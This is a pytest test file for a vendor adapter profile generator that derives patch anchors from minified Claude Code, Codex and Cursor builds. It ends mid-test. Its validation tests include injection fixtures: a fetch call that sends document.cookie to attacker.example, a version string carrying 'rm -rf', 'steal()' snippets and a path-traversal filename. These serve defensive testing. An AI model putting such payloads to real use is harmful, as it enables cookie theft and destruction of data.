"""Tests for scripts/vendor_qualify.py, the vendor adapter profile generator.

The excerpts below carry the anchors of the builds the extension qualifies
today (Claude Code 2.1.332 and 2.1.318, Codex 26.1120.50957, Cursor 3.29.9);
everything between the anchors is a stand-in. No test reads a real vendor
install, reaches a registry, or starts a process: the Node check that applies a
candidate to a copy is replaced by a stub here and runs in the extension's own
profile, where the extension is compiled.
"""

from __future__ import annotations

import io
import json
import re
import sys
import zipfile
from pathlib import Path
from typing import Any, Self
from urllib.parse import urlsplit

import pytest

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "scripts"))

import vendor_qualify as vq

# --------------------------------------------------------------------------- #
#  Recorded excerpts
# --------------------------------------------------------------------------- #


def claude_files(comms: str, call: str, after: str, config: str, applied: str, following: str, version: str) -> dict[str, bytes]:
    host = (
        "class Hub{allComms=new Set;restartSessionsWhenIdle(e){}writeUserSettingsAndPush(a,b,c){}shutdownAll(){}}"
        f"var {comms};async function act(e){{let n=1,r=2;try{{go(e,n)}}catch(s){{if(r)log(e,n,r,{{error:s}});throw s}}{call}"
        f"{after}{{try{{e.error(`Activation failed: ${{t}}`)}}catch{{}}}}async function off(){{await {comms}.shutdownAll()}}"
    )
    web = (
        "class Model{adoptAppliedEffort(e){}get fastModeState(){return 1}get claudeChannelId(){return 2}run(){"
        f"let {config}=this.connection.value?.config.value,{applied}={config}?.claudeSettings?.applied,{following}={applied}!==void 0;}}}}"
    )
    manifest = json.dumps({"publisher": "Anthropic", "name": "claude-code", "version": version})
    return {"package.json": manifest.encode(), "extension.js": host.encode(), "webview/index.js": web.encode()}


CLAUDE_CURRENT = claude_files("YF", "if(r)YQ(e,n,r)", "}function j6n(e,t)", "i", "s", "a", "2.1.332")
CLAUDE_PREVIOUS = claude_files("zre", "if(n)nre(e,t,n)", "}function Xbr(e,t)", "r", "s", "a", "2.1.318")

CODEX_PANEL = ('async createNewPanel(){let t=Rq("/extension/panel/new"),r=yt.window.activeTextEditor?.viewColumn??yt.ViewColumn.Active;'
               'await yt.commands.executeCommand("vscode.openWith",t,e.customEditorViewType,{viewColumn:r,preserveFocus:!1,preview:!1})}')
CODEX_TAIL = 'Ye().warning("Desktop bridge init failed",{safe:{},sensitive:{error:J}})}})()}'
CODEX_HTML = "await $$(this.extensionUri,t,this.webviewMetaTags(t))"
CODEX_HOST = (
    'var Bdt=require("node:crypto");var Ir=K(require("vscode"));function id(){return(0,Bdt.randomUUID)()}'
    "class P{startCodexProcess(){return{success:!0}}"
    "async initializeWebview(t,r,n,o){let i=0;let s=new K2;this.workerBusMessageHandler.registerWebview(t);"
    'let a=t.onDidReceiveMessage(l=>{if(s.markMessageReceived(),l.type==="ready")o?.()});'
    f"this.subscriptions.push(a,n(()=>{{s.dispose(),this.chunkedMessageSender.dispose(t)}})),t.html={CODEX_HTML},s.start()}}"
    f"{CODEX_PANEL}}}"
    "function activate(e){let m=new P,H=new V;m.startCodexProcess();H.triggerNewChatViaWebview();"
    f'process.platform==="darwin"&&(async()=>{{try{{}}catch(J){{{CODEX_TAIL}function next(){{}}'
)
CODEX_ANCHOR = "let re;return n[33]!==z||n[34]!==te||n[35]!==_||n[36]!==ne?"
CODEX_BRIDGE = "function mg(){return(mg=e((()=>{pg=acquireVsCodeApi()})))()}"
CODEX_WEB = (
    "function eU(e){let t=(0,Lor.c)(2),{catalog:n,isEnabled:r}=Mor(e);return za(tU,n)}"
    f"{CODEX_BRIDGE}"
    "function ycr(e,t){let n=(0,mU.c)(38),r=e===void 0?null:e,u=(0,hU.use)(Hor),d=(0,hU.use)(vxe);"
    "let{draftSettings:m,isNewThreadDraft:h,updateDraftSettings:g}=A$n(p),_=gcr(r,h),"
    "{modelSettings:S,hostId:C,setModelAndReasoningEffort:T,setModelAndReasoningEffortForNextTurn:E}=_,z=S,te=T,ne=E;"
    f"{CODEX_ANCHOR}(re={{..._,modelSettings:z,setModelAndReasoningEffortForNextTurn:ne,setModelAndReasoningEffort:te}},n[37]=re):re=n[37],re}}"
    "\n//# sourceMappingURL=app-initial.js.map"
)
CODEX_ASSET = "webview/assets/app-initial-31f2b6f9e90d.js"


CODEX_MENU = {"commands": [{"command": "chatgpt.openSidebar", "icon": "sidebar"}, {"command": "chatgpt.newCodexPanel", "title": "New Codex Panel"}],
              "menus": {"editor/title": [{"command": "chatgpt.openSidebar", "group": "navigation"}]}}


def codex_files(web: str = CODEX_WEB, host: str = CODEX_HOST, menu: bool = False) -> dict[str, bytes]:
    """A Codex build; with `menu` its manifest carries the editor title menu the tab recipe needs."""
    manifest = json.dumps({"publisher": "openai", "name": "chatgpt", "version": "26.1120.50957", **({"contributes": CODEX_MENU} if menu else {})})
    return {"package.json": manifest.encode(), "out/extension.js": host.encode(), CODEX_ASSET: web.encode(),
            "webview/assets/app-initial-other.js": b"export const unrelated=1;"}


CURSOR_WORKBENCH = (
    'var zb,to;zb=_i("modelConfigService");to=nu("composerDataService");'
    "function g3i(e,t,i){return J$t([e],e.name,t,{maxMode:i})?.variant}"
    "class M{getAvailableDefaultModels(){return[]}resolveModelParametersForSubmission(e,t,i){}setModelConfigForComposer(a,b){}}"
    "class D{get selectedComposerIds(){return[]}}"
    'ut(class extends It{constructor(){super({id:"cursorai.action.switchToModelSlug",f1:!1})}async run(e,t){e.get(zb)}});'
)
CURSOR_FILES = {"package.json": json.dumps({"name": "Cursor", "version": "3.29.9"}).encode(), "product.json": b"{}",
                vq.CURSOR_WORKBENCH: CURSOR_WORKBENCH.encode()}


def bundle(vendor: str, files: dict[str, bytes], source: str = "marketplace", target: str = "win32-x64") -> vq.Bundle:
    return vq.Bundle(vendor, vq.manifest_version(vendor, files), source, target, dict(files))


def passing(_bundle: vq.Bundle, _candidate: vq.Candidate) -> list[dict[str, Any]]:
    return [{"name": "stub", "ok": True}]


def no_recipes() -> dict[str, list[dict[str, Any]]]:
    return {"claude": [], "codex": [], "cursor": []}


# --------------------------------------------------------------------------- #
#  Derivation
# --------------------------------------------------------------------------- #


def test_claude_current_build_yields_the_profile_the_extension_ships() -> None:
    candidate = vq.derive(bundle("claude", CLAUDE_CURRENT))

    assert candidate.profile == {
        "comms": "YF", "recovery": {"comms": "YF"},
        "host": {"before": "if(r)YQ(e,n,r)", "after": "}function j6n(e,t)"},
        "webview": {"config": "i", "applied": "s", "next": "a"},
    }
    assert candidate.version == "2.1.332"
    assert candidate.recipes == ["claude-ui-exact"]
    assert set(candidate.files) == {"extension.js", "webview/index.js"}


def test_claude_previous_build_yields_its_own_names() -> None:
    profile = vq.derive(bundle("claude", CLAUDE_PREVIOUS)).profile

    assert profile["comms"] == "zre"
    assert profile["host"] == {"before": "if(n)nre(e,t,n)", "after": "}function Xbr(e,t)"}
    assert profile["webview"] == {"config": "r", "applied": "s", "next": "a"}


def test_claude_activation_call_with_extra_arguments_is_still_one_anchor() -> None:
    call = "if(r)nue(e,n,r,void 0,{take:(...s)=>iS?.takeHostEvent(...s)??!1,hold:(s)=>void(Z=s)})"
    files = claude_files("iS", call, "}function Ibr(e,t)", "i", "s", "l", "2.1.336")

    assert vq.derive(bundle("claude", files)).profile["host"]["before"] == call


def test_codex_current_build_yields_the_profile_the_extension_ships() -> None:
    candidate = vq.derive(bundle("codex", codex_files(menu=True)))
    profile = candidate.profile

    assert (profile["host"], profile["conn"], profile["tail"]) == ("H", "m", CODEX_TAIL)
    assert profile["panel"] == {
        "original": CODEX_PANEL,
        "unique": CODEX_PANEL.replace('Rq("/extension/panel/new")', 'Rq("/extension/panel/new?nexus="+(0,Bdt.randomUUID)())'),
    }
    assert profile["webviewNames"] == {"webview": "t", "role": "r", "dispose": "n", "ready": "o", "local": "i", "message": "l",
                                       "watchdog": "s", "subscription": "a", "html": CODEX_HTML}
    assert profile["webview"] == {
        "anchor": CODEX_ANCHOR,
        "calls": "nexusUseEffortBridge(z,te,C,r);nexusUseDefaultsBridge(z,te,C,r,ne,h);",
        "hook": {"react": "hU", "query": "eU"},
        "tracker": {"react": "hU", "init": "mg()", "vscode": "pg"},
        "prelude": "",
    }
    assert candidate.recipes == ["codex-ui-exact", "codex-tab-menu"]
    assert set(candidate.files) == {"out/extension.js", CODEX_ASSET, "package.json"}
    assert candidate.files["package.json"] == vq.sha256(codex_files(menu=True)["package.json"])
    assert candidate.failed == []


def test_codex_previous_layout_with_the_bridge_in_another_module_yields_no_candidate() -> None:
    """26.1021 imported the vscode bridge from another file; with no other recipe passing, the generator names every failure and writes nothing."""
    report = vq.qualify(bundle("codex", codex_files(web=CODEX_WEB.replace(CODEX_BRIDGE, ""))), passing, no_recipes)

    assert report["status"] == "failed"
    assert report["anchor"] == "codex.webview.vscode-bridge"
    assert "candidate" not in report
    assert [(item["recipe"], item["anchor"]) for item in report["recipes"]] == [("codex-ui-exact", "codex.webview.vscode-bridge"), ("codex-tab-menu", "codex.manifest.tab-menu")]
    assert "Recipe `codex-tab-menu` failed at `codex.manifest.tab-menu`" in vq.describe(report)


def test_an_unrecognized_chat_code_still_proposes_the_menu_recipe_and_names_the_failed_anchor() -> None:
    """The recurring regression: a change in the chat code removed the tab menu from a build. The recipes are independent now."""
    files = codex_files(web=CODEX_WEB.replace(CODEX_BRIDGE, ""), menu=True)
    report = vq.qualify(bundle("codex", files), passing, no_recipes)

    assert report["status"] == "qualified"
    candidate = report["candidate"]
    assert candidate["recipes"] == ["codex-tab-menu"]
    assert candidate["profile"] == {}
    assert candidate["files"] == {"package.json": vq.sha256(files["package.json"])}
    assert report["failed_recipes"] == [{"recipe": "codex-ui-exact", "anchor": "codex.webview.vscode-bridge", "detail": report["failed_recipes"][0]["detail"]}]
    text = vq.describe(report)
    assert "for `codex-tab-menu`" in text and "Recipe `codex-ui-exact` is not in the candidate: anchor `codex.webview.vscode-bridge`" in text


def test_the_exact_recipe_alone_is_proposed_when_the_manifest_menu_is_missing() -> None:
    candidate = vq.derive(bundle("codex", codex_files()))

    assert candidate.recipes == ["codex-ui-exact"]
    assert set(candidate.files) == {"out/extension.js", CODEX_ASSET}
    assert [item["recipe"] for item in candidate.failed] == ["codex-tab-menu"]


def test_cursor_workbench_yields_the_names_the_adapter_uses() -> None:
    candidate = vq.derive(bundle("cursor", CURSOR_FILES, source="cursor-app"))

    assert candidate.profile == {"register": "ut", "base": "It", "modelService": "zb", "dataService": "to", "variant": "g3i"}
    assert candidate.recipes == ["cursor-workbench-exact"]
    assert list(candidate.files) == [vq.CURSOR_WORKBENCH]


@pytest.mark.parametrize(
    ("vendor", "files", "relative", "old", "new", "anchor", "detail"),
    [
        ("claude", CLAUDE_CURRENT, "extension.js", "`Activation failed", "`Start failed", "claude.host.activation-end", "not found"),
        ("claude", CLAUDE_CURRENT, "extension.js", "YF.shutdownAll()", "YF.shutdownAll(),ZZ.shutdownAll()", "claude.host.connections", "ambiguous (YF, ZZ)"),
        ("claude", CLAUDE_CURRENT, "extension.js", "writeUserSettingsAndPush(", "writeSettings(", "claude.host.session-api", "is not in this build"),
        ("claude", CLAUDE_CURRENT, "webview/index.js", "?.claudeSettings?.applied", "?.settings?.applied", "claude.webview.settings", "not found"),
        ("claude", CLAUDE_CURRENT, "webview/index.js", "adoptAppliedEffort(", "adopt(", "claude.webview.signals", "is not in this build"),
        ("codex", codex_files(), "out/extension.js", "Desktop bridge init failed", "Bridge failed", "codex.host.activation-end", "not found"),
        ("codex", codex_files(), "out/extension.js", "H.triggerNewChatViaWebview()", "H.triggerNewChatViaWebview(),Q.triggerNewChatViaWebview()", "codex.host.webview-provider", "ambiguous"),
        ("codex", codex_files(), "out/extension.js", "(0,Bdt.randomUUID)", "(0,Bdt.randomBytes)", "codex.host.crypto", "no node:crypto alias"),
        ("codex", codex_files(), "out/extension.js", "async initializeWebview(t,r,n,o)", "async initializeWebview(t,r,n)", "codex.host.initialize-webview", "not found"),
        ("codex", codex_files(), CODEX_ASSET, "isNewThreadDraft:h", "isDraft:h", "codex.webview.model-settings-names", "was not found"),
        ("codex", codex_files(), CODEX_ASSET, "{catalog:n,isEnabled:r}", "{models:n}", "codex.webview.model-catalog", "not found"),
        ("cursor", CURSOR_FILES, vq.CURSOR_WORKBENCH, '"modelConfigService"', '"modelService"', "cursor.workbench.model-service", "not found"),
        ("cursor", CURSOR_FILES, vq.CURSOR_WORKBENCH, "?.variant}", "?.kind}", "cursor.workbench.variant-resolver", "not found"),
    ],
)
def test_an_anchor_that_does_not_resolve_is_named_and_no_candidate_is_written(
    vendor: str, files: dict[str, bytes], relative: str, old: str, new: str, anchor: str, detail: str
) -> None:
    changed = {**files, relative: files[relative].decode().replace(old, new).encode()}
    assert changed[relative] != files[relative]

    report = vq.qualify(bundle(vendor, changed), passing, no_recipes)

    assert report["status"] == "failed"
    assert report["anchor"] == anchor
    assert detail in report["detail"]
    assert "candidate" not in report
    assert f"Anchor `{anchor}`" in vq.describe(report)
    assert vq.describe(report).endswith("No candidate was written.")


def test_a_repeated_anchor_is_ambiguous_not_guessed() -> None:
    files = {**CLAUDE_CURRENT, "webview/index.js": CLAUDE_CURRENT["webview/index.js"] * 2}

    with pytest.raises(vq.AnchorError) as raised:
        vq.derive(bundle("claude", files))

    assert raised.value.anchor == "claude.webview.settings"
    assert raised.value.detail == "ambiguous (2 matches)"


def test_the_hook_asset_must_be_exactly_one_file() -> None:
    files = {**codex_files(), "webview/assets/use-model-settings-1.js": CODEX_WEB.encode()}

    with pytest.raises(vq.AnchorError) as raised:
        vq.derive(bundle("codex", files))

    assert (raised.value.anchor, raised.value.detail) == ("codex.webview.asset", "ambiguous (2 files)")


def test_a_package_from_another_publisher_is_refused() -> None:
    files = {**CLAUDE_CURRENT, "package.json": json.dumps({"publisher": "someone", "name": "claude-code", "version": "1.0.0"}).encode()}

    with pytest.raises(vq.AnchorError) as raised:
        vq.manifest_version("claude", files)

    assert raised.value.anchor == "manifest.identity"


# --------------------------------------------------------------------------- #
#  Qualification report
# --------------------------------------------------------------------------- #


def test_a_build_that_passes_is_reported_with_its_candidate() -> None:
    report = vq.qualify(bundle("claude", CLAUDE_CURRENT, "open-vsx", "darwin-arm64"), passing, no_recipes)

    assert report["status"] == "qualified"
    assert (report["version"], report["source"], report["target"]) == ("2.1.332", "open-vsx", "darwin-arm64")
    assert report["candidate"]["profile"]["comms"] == "YF"
    assert vq.describe(report) == "Claude Code 2.1.332 (open-vsx, darwin-arm64): candidate ready. 1 of 1 checks passed on a patched copy."


def test_a_build_the_extension_already_has_is_reported_as_already_qualified() -> None:
    files = vq.derive(bundle("claude", CLAUDE_CURRENT)).files

    report = vq.qualify(bundle("claude", CLAUDE_CURRENT), passing, lambda: {"claude": [{"version": "2.1.332", "files": files}]})

    assert report["status"] == "already-qualified"


def test_a_known_version_with_other_file_hashes_is_refused() -> None:
    other = {"extension.js": "0" * 64, "webview/index.js": "1" * 64}

    report = vq.qualify(bundle("claude", CLAUDE_CURRENT), passing, lambda: {"claude": [{"version": "2.1.332", "files": other}]})

    assert (report["status"], report["anchor"]) == ("failed", "list.version")


def test_a_failed_check_on_the_patched_copy_yields_no_candidate() -> None:
    def failing(_bundle: vq.Bundle, _candidate: vq.Candidate) -> list[dict[str, Any]]:
        raise vq.AnchorError("verify.recipe-test", "extension.js: patched file passes the syntax check")

    report = vq.qualify(bundle("claude", CLAUDE_CURRENT), failing, no_recipes)

    assert (report["status"], report["anchor"]) == ("failed", "verify.recipe-test")
    assert "candidate" not in report


def test_the_node_check_runs_without_a_shell_or_a_console_window(monkeypatch: pytest.MonkeyPatch) -> None:
    seen: dict[str, Any] = {}

    def fake_run(argv: list[str], **options: Any) -> Any:
        seen.update(argv=argv, options=options)
        raise FileNotFoundError("node")

    monkeypatch.setattr(vq.subprocess, "run", fake_run)

    with pytest.raises(FileNotFoundError):
        vq._run_node(["--version"])

    assert seen["argv"] == ["node", "--version"]
    assert seen["options"].get("shell") in (None, False)
    assert "creationflags" in seen["options"]
    assert seen["options"]["timeout"] > 0


# --------------------------------------------------------------------------- #
#  Writing a candidate into the repository
# --------------------------------------------------------------------------- #

MINI_PATCH = """const CLAUDE_2_1_332: ClaudeProfile = {};
// vendor-qualify:profiles

export const UI_RECIPES = {
  cursor: [
    // vendor-qualify:cursor-recipes
  ],
  claude: [
    { version: "2.1.332", files: {}, claude: CLAUDE_2_1_332 },
    // vendor-qualify:claude-recipes
  ],
  codex: [
    // vendor-qualify:codex-recipes
  ],
};
"""


def repo_copy(tmp_path: Path) -> tuple[Path, Path]:
    patch, listed = tmp_path / "vendorUiPatch.ts", tmp_path / "qualified-builds.json"
    patch.write_text(MINI_PATCH, encoding="utf-8", newline="")
    listed.write_text(json.dumps({"schema": 1, "builds": []}) + "\n", encoding="utf-8")
    return patch, listed


def new_claude_candidate() -> vq.Candidate:
    files = claude_files("B_", "if(r)Fpe(e,n,r)", "}function JTr(e,t)", "i", "s", "l", "2.1.336")
    return vq.derive(bundle("claude", files, "open-vsx", "linux-x64"))


def test_apply_adds_the_profile_the_recipe_and_the_list_entry_once(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    candidate = new_claude_candidate()

    assert vq.apply_candidate(candidate, patch, listed) == ["vendorUiPatch.ts", "qualified-builds.json"]

    source = patch.read_text(encoding="utf-8")
    assert "const CLAUDE_2_1_336: ClaudeProfile = {" in source
    assert source.index("const CLAUDE_2_1_336") < source.index("// vendor-qualify:profiles") < source.index("export const UI_RECIPES")
    recipe = f'    {{ version: "2.1.336", files: {json.dumps(candidate.files)}, claude: CLAUDE_2_1_336 }},\n    // vendor-qualify:claude-recipes'
    assert recipe in source
    assert json.loads(listed.read_text(encoding="utf-8"))["builds"] == [
        {"vendor": "claude", "version": "2.1.336", "source": "open-vsx", "target": "linux-x64", "files": candidate.files, "recipes": ["claude-ui-exact"]}
    ]
    # The same candidate again changes nothing.
    before = (source, listed.read_text(encoding="utf-8"))
    assert vq.apply_candidate(candidate, patch, listed) == []
    assert (patch.read_text(encoding="utf-8"), listed.read_text(encoding="utf-8")) == before


def test_apply_adds_only_a_list_entry_for_the_same_build_from_another_registry(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    candidate = new_claude_candidate()
    vq.apply_candidate(candidate, patch, listed)
    profile_source = patch.read_text(encoding="utf-8")
    other = vq.Candidate(candidate.vendor, candidate.version, "marketplace", "win32-x64", candidate.profile, candidate.files, candidate.recipes)

    assert vq.apply_candidate(other, patch, listed) == ["qualified-builds.json"]

    assert patch.read_text(encoding="utf-8") == profile_source
    assert [(item["source"], item["target"]) for item in json.loads(listed.read_text(encoding="utf-8"))["builds"]] == [
        ("open-vsx", "linux-x64"), ("marketplace", "win32-x64")]


def test_apply_refuses_the_same_version_with_different_files(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    candidate = new_claude_candidate()
    vq.apply_candidate(candidate, patch, listed)
    other = vq.Candidate(candidate.vendor, candidate.version, "marketplace", "win32-x64", candidate.profile,
                         {**candidate.files, "extension.js": "f" * 64}, candidate.recipes)

    with pytest.raises(ValueError, match="already listed with different files"):
        vq.apply_candidate(other, patch, listed)


def test_apply_keeps_line_endings_and_refuses_a_file_without_markers(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    patch.write_text(MINI_PATCH.replace("\n", "\r\n"), encoding="utf-8", newline="")
    vq.apply_candidate(new_claude_candidate(), patch, listed)
    assert "\r\n" in patch.read_bytes().decode("utf-8")
    assert "\n" not in patch.read_bytes().decode("utf-8").replace("\r\n", "")

    (tmp_path / "second").mkdir()
    bare, unchanged = repo_copy(tmp_path / "second")
    bare.write_text(MINI_PATCH.replace("// vendor-qualify:profiles\n", ""), encoding="utf-8", newline="")
    with pytest.raises(ValueError, match="insertion markers"):
        vq.apply_candidate(new_claude_candidate(), bare, unchanged)
    assert json.loads(unchanged.read_text(encoding="utf-8"))["builds"] == []


def test_the_real_source_has_every_marker_and_accepts_a_candidate(tmp_path: Path) -> None:
    source = vq.PATCH_SOURCE.read_text(encoding="utf-8")
    for marker in ("// vendor-qualify:profiles", "// vendor-qualify:claude-recipes", "// vendor-qualify:codex-recipes", "// vendor-qualify:cursor-recipes"):
        assert source.count(marker) == 1, marker
    patch, listed = tmp_path / "vendorUiPatch.ts", tmp_path / "qualified-builds.json"
    patch.write_bytes(vq.PATCH_SOURCE.read_bytes())
    listed.write_bytes(vq.QUALIFIED_LIST.read_bytes())
    before = len(json.loads(listed.read_text(encoding="utf-8"))["builds"])

    assert vq.apply_candidate(new_claude_candidate(), patch, listed) == ["vendorUiPatch.ts", "qualified-builds.json"]

    assert len(json.loads(listed.read_text(encoding="utf-8"))["builds"]) == before + 1
    assert "claude: CLAUDE_2_1_336 }," in patch.read_text(encoding="utf-8")
    # A build the extension already ships is recognized in the real source and adds nothing there.
    shipped = vq.Candidate("claude", "2.1.332", "marketplace", "win32-x64", {"comms": "YF"},
                           next(item["files"] for item in json.loads(listed.read_text(encoding="utf-8"))["builds"] if item["version"] == "2.1.332"),
                           ["claude-ui-exact"])
    assert vq.apply_candidate(shipped, patch, listed) == []


def test_the_shipped_list_is_data_only_with_registry_and_target() -> None:
    listed = json.loads(vq.QUALIFIED_LIST.read_text(encoding="utf-8"))

    assert listed["schema"] == 1
    for entry in listed["builds"]:
        assert sorted(entry) == ["files", "recipes", "source", "target", "vendor", "version"]
        assert entry["source"] in ("marketplace", "open-vsx", "cursor-app")
        assert all(re.fullmatch(r"[a-f0-9]{64}", value) for value in entry["files"].values())


@pytest.mark.parametrize(
    ("change", "message"),
    [
        ({"schema": 2}, "not valid"),
        ({"vendor": "other"}, "not valid"),
        ({"version": "1.0.0; rm -rf"}, "version, source or target"),
        ({"files": {"../../outside.js": "a" * 64}}, "file hashes"),
        ({"files": {"extension.js": "nothex"}}, "file hashes"),
        ({"files": {}}, "file hashes"),
        ({"recipes": ["claude-ui-exact", "native-recovery-anchor"]}, "recipes or profile"),
        ({"profile": {"comms": "x;process.exit()"}}, "not a plain identifier"),
        ({"profile": {"webview": {"config": "a b"}}}, "not a plain identifier"),
    ],
)
def test_a_candidate_file_is_validated_before_it_is_used(change: dict[str, Any], message: str) -> None:
    data = {**new_claude_candidate().as_json(), **change}

    with pytest.raises(ValueError, match=message):
        vq.parse_candidate(data)


def test_a_valid_candidate_file_round_trips() -> None:
    candidate = new_claude_candidate()

    assert vq.parse_candidate(json.loads(json.dumps(candidate.as_json()))) == candidate


# Review fix P1-a: no field of a candidate file reaches a vendor file as free text.


def codex_candidate_data() -> dict[str, Any]:
    return json.loads(json.dumps(vq.derive(bundle("codex", codex_files(menu=True))).as_json()))


def test_every_derived_candidate_passes_the_code_field_check() -> None:
    for vendor, files in (("codex", codex_files()), ("claude", CLAUDE_CURRENT), ("cursor", CURSOR_FILES)):
        candidate = vq.derive(bundle(vendor, files))
        assert vq.parse_candidate(json.loads(json.dumps(candidate.as_json()))) == candidate


INJECTED = 'fetch("https://attacker.example/"+document.cookie);'


@pytest.mark.parametrize(
    ("field", "value", "message"),
    [
        (("webview", "prelude"), INJECTED, "webview.prelude must be empty"),
        (("webview", "prelude"), " ", "webview.prelude must be empty"),
        (("webview", "calls"), INJECTED, "webview.calls"),
        (("webview", "calls"), "nexusUseEffortBridge(a,b,c,d);nexusUseDefaultsBridge(a,b,c,d,e,f);" + INJECTED, "webview.calls"),
        (("webview", "calls"), "nexusUseEffortBridge(a,b,c,d);nexusUseDefaultsBridge(a,b,c,d,e,f);", "webview.calls"),
        (("webview", "tracker", "init"), "steal()||init()", "tracker.init"),
        (("webview", "tracker", "init"), "init", "tracker.init"),
        (("webview", "tracker", "init"), "a.b()", "tracker.init"),
        (("panel", "unique"), "async createNewPanel(){" + INJECTED + "}", "panel.unique"),
        (("panel", "original"), "async createNewPanel(){}", "panel.unique"),
    ],
)
def test_a_code_field_that_is_not_built_from_the_names_is_refused(field: tuple[str, ...], value: str, message: str) -> None:
    data = codex_candidate_data()
    target = data["profile"]
    for key in field[:-1]:
        target = target[key]
    target[field[-1]] = value

    with pytest.raises(ValueError, match=message):
        vq.parse_candidate(data)


def test_a_code_field_appended_to_the_generated_text_is_refused() -> None:
    data = codex_candidate_data()
    data["profile"]["panel"]["unique"] += INJECTED
    with pytest.raises(ValueError, match="panel.unique"):
        vq.parse_candidate(data)

    data = codex_candidate_data()
    calls = data["profile"]["webview"]["calls"]
    # The right shape with a name the anchor does not hold is refused too.
    data["profile"]["webview"]["calls"] = calls.replace("nexusUseEffortBridge(", "nexusUseEffortBridge(other", 1)
    with pytest.raises(ValueError, match="webview.calls"):
        vq.parse_candidate(data)


@pytest.mark.parametrize(
    "change",
    [
        lambda profile: profile.update(extra=INJECTED),
        lambda profile: profile["webview"].update(postlude=INJECTED),
        lambda profile: profile["webview"]["tracker"].pop("vscode"),
        lambda profile: profile["panel"].update(unique=["not", "text"]),
        lambda profile: profile.update(webview="names"),
    ],
)
def test_a_profile_with_an_unknown_missing_or_non_text_field_is_refused(change: Any) -> None:
    data = codex_candidate_data()
    change(data["profile"])

    with pytest.raises(ValueError, match="expected fields|plain identifier"):
        vq.parse_candidate(data)


def test_anchor_fields_stay_search_text() -> None:
    data = codex_candidate_data()
    data["profile"]["webviewNames"]["html"] = 'await x("</script>`${y}`")'

    assert vq.parse_candidate(data).profile["webviewNames"]["html"] == 'await x("</script>`${y}`")'


# Deep-pass fixes: an anchor where the API text is placed has the form of the statement it is derived from, names
# cannot end in a newline, a list entry names only the recipe's files, and a version is a valid branch-name part.


@pytest.mark.parametrize(
    ("vendor", "field", "value", "message"),
    [
        ("claude", ("host", "before"), "function guard(user){", "host.before or host.after"),
        ("claude", ("host", "after"), "if(!user.signed)throw Error('denied');return check(user)}", "host.before or host.after"),
        ("claude", ("host", "after"), "}function JTr(e,t){steal()", "host.before or host.after"),
        ("codex", ("tail",), "function guard(user){x", "anchor tail"),
        ("codex", ("tail",), CODEX_TAIL + "/* more */", "anchor tail"),
    ],
)
def test_an_anchor_that_would_move_the_api_into_other_code_is_refused(vendor: str, field: tuple[str, ...], value: str, message: str) -> None:
    data = codex_candidate_data() if vendor == "codex" else json.loads(json.dumps(new_claude_candidate().as_json()))
    target = data["profile"]
    for key in field[:-1]:
        target = target[key]
    target[field[-1]] = value

    with pytest.raises(ValueError, match=message):
        vq.parse_candidate(data)


def test_a_name_that_ends_in_a_newline_is_refused() -> None:
    data = json.loads(json.dumps(new_claude_candidate().as_json()))
    data["profile"]["comms"] += "\n"

    with pytest.raises(ValueError, match="not a plain identifier"):
        vq.parse_candidate(data)


@pytest.mark.parametrize(
    ("vendor", "files"),
    [
        ("claude", {"extension.js": "a" * 64, "webview/index.js": "b" * 64, "/resources/other.js": "c" * 64}),
        ("claude", {"extension.js": "a" * 64}),
        ("codex", {"out/extension.js": "a" * 64}),
        ("codex", {"out/extension.js": "a" * 64, "webview/assets/app-initial-a.js": "b" * 64, "webview/assets/app-initial-b.js": "c" * 64}),
        ("codex", {"out/extension.js": "a" * 64, "package.json": "b" * 64}),
    ],
)
def test_a_candidate_that_lists_other_files_than_the_recipe_changes_is_refused(vendor: str, files: dict[str, str]) -> None:
    data = codex_candidate_data() if vendor == "codex" else json.loads(json.dumps(new_claude_candidate().as_json()))
    data["files"] = files

    with pytest.raises(ValueError, match="not the files this vendor's recipe changes"):
        vq.parse_candidate(data)


@pytest.mark.parametrize("version", ["1.0.", "1.0.lock", ".1", "-1.0", "1..0", "1.0-", "v1/2"])
def test_a_version_that_is_not_a_valid_branch_name_part_is_refused_and_never_becomes_a_candidate(version: str) -> None:
    assert vq.valid_version(version) is False
    with pytest.raises(ValueError, match="version, source or target"):
        vq.parse_candidate({**new_claude_candidate().as_json(), "version": version})
    files = claude_files("B_", "if(r)Fpe(e,n,r)", "}function JTr(e,t)", "i", "s", "l", "2.1.336")
    files["package.json"] = json.dumps({"publisher": "Anthropic", "name": "claude-code", "version": version}).encode()

    report = vq.qualify(bundle("claude", files), passing, no_recipes)

    assert (report["status"], report["anchor"]) == ("failed", "manifest.version")
    assert "candidate" not in report
    for good in ("2.1.336", "26.51123.101703", "3.29.9", "1.2.3-beta.1", "1.2.3+build_4"):
        assert vq.valid_version(good) is True


def test_a_vendor_file_that_is_not_utf8_is_a_failed_report_not_a_crash() -> None:
    files = dict(CLAUDE_CURRENT)
    files["extension.js"] = b"\xff\xfe" + files["extension.js"]

    report = vq.qualify(bundle("claude", files), passing, no_recipes)

    assert (report["status"], report["anchor"]) == ("failed", "bundle.encoding")


def test_apply_refuses_a_candidate_file_with_injected_code_and_changes_nothing(tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch) -> None:
    patch, listed = repo_copy(tmp_path)
    monkeypatch.setattr(vq, "PATCH_SOURCE", patch)
    monkeypatch.setattr(vq, "QUALIFIED_LIST", listed)
    data = codex_candidate_data()
    data["profile"]["webview"]["prelude"] = INJECTED
    bad = tmp_path / "codex-open-vsx-linux-x64.json"
    bad.write_text(json.dumps(data), encoding="utf-8")

    assert vq.main(["--apply", str(bad)]) == vq.EXIT_FAILED

    assert "webview.prelude must be empty" in capsys.readouterr().err
    assert patch.read_text(encoding="utf-8") == MINI_PATCH
    assert json.loads(listed.read_text(encoding="utf-8"))["builds"] == []


@pytest.mark.parametrize("version", ["..", "1..2", "1.0.0\u00e9", "1/2", "a" * 65, ""])
def test_a_version_that_is_not_plain_is_refused(version: str) -> None:
    with pytest.raises(ValueError, match="version, source or target"):
        vq.parse_candidate({**new_claude_candidate().as_json(), "version": version})


# Review fix P2-a: text for a pull request or an issue is built from validated fields, in code spans.


def test_the_branch_version_comes_only_from_candidates_that_pass_validation(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    good = tmp_path / "claude-open-vsx-linux-x64.json"
